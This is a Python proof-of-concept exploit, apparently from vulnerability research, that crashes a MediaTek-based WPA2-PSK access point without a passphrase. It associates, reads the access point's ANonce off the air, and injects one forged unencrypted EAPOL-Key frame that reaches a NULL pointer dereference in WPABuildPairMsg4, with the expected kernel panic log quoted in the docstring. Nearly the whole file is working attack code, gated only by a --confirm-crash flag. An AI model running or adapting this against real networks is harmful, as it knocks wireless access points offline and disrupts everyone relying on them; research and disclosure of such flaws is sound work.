#!/usr/bin/env python3
"""NULL pointer dereference in WPABuildPairMsg4() from one unencrypted EAPOL-Key frame. THE ACCESS POINT REBOOTS.

No passphrase. Target: a network with WPA2-PSK enabled (association needs no key).
  1  Open System authentication
  2  normal WPA2-PSK association request                        -> accepted; the access point transmits message 1
  3  one unencrypted EAPOL-Key frame with Key Information 0x01ff, MIC all zero, a replay counter larger than the one
     in use, and the Key Nonce field set to the ANonce of the access point's own message 1 (taken from the air)
The frame is treated as message 3 of the handshake, which only a station-side interface should ever process.
Expected kernel log:  pc : WPABuildPairMsg4+0x350/0x928 [mt_wifi] ... PeerPairMsg3Action ... Kernel panic
With a zero or wrong nonce the frame reaches PeerPairMsg3Action but returns early (no crash); try --zero-nonce to see that.
"""
import struct, sys, time
import os as _os, sys as _sys; _sys.path.insert(0, _os.path.dirname(_os.path.abspath(__file__)))
from mtkpoc import dot11 as d, air as A


def main():
    p = A.base_parser(__doc__)
    p.add_argument('--zero-nonce', action='store_true', help='control: send the frame with an all-zero nonce (no crash expected)')
    p.add_argument('--confirm-crash', action='store_true', help='required: confirms that rebooting the access point is intended')
    a = p.parse_args()
    if not (a.confirm_crash or a.dry_run or a.zero_nonce): sys.exit('this proof reboots the access point; pass --confirm-crash to run it')
    air = A.Air(a); ssid = a.ssid.encode(); sta = d.mac(a.sta); air.listen()
    A.say('authentication status', A.open_auth(air, sta))
    r = A.associate(air, sta, ssid, d.rsn(d.AKM_PSK, 0) + d.TAIL)
    A.say('WPA2-PSK association:', 'no response seen' if r is None else 'status %d AID %d' % r)
    nonce = bytes(32)
    if not a.zero_nonce and not a.dry_run:
        m1 = A.wait_eapol(air, sta, lambda i: i & 0x0188 == 0x0088, 4.0)
        if not m1: sys.exit('no message 1 seen on the air')
        nonce = m1['nonce']; A.say('message 1 received: ANonce %s' % nonce.hex())
    f3 = d.data_to_ap(air.bssid, sta, air.bssid, 0x888e, d.eapol_key(0x01ff, struct.pack('>Q', 0x10000), nonce), seq=0x30)
    air.send(f3, 'EAPOL-Key 0x01ff'); A.say('frame 3 sent; watching beacons for 12 s')
    age = air.watch_beacons(12)
    if age is not None: print('RESULT:', 'beacons STOPPED (last one %.0f s ago): the access point is down' % age if age > 5 else 'access point still beaconing')
    if a.zero_nonce: air.send(d.deauth(air.bssid, sta), 'deauthentication (clean-up)')
    air.close()


if __name__ == '__main__':
    main()
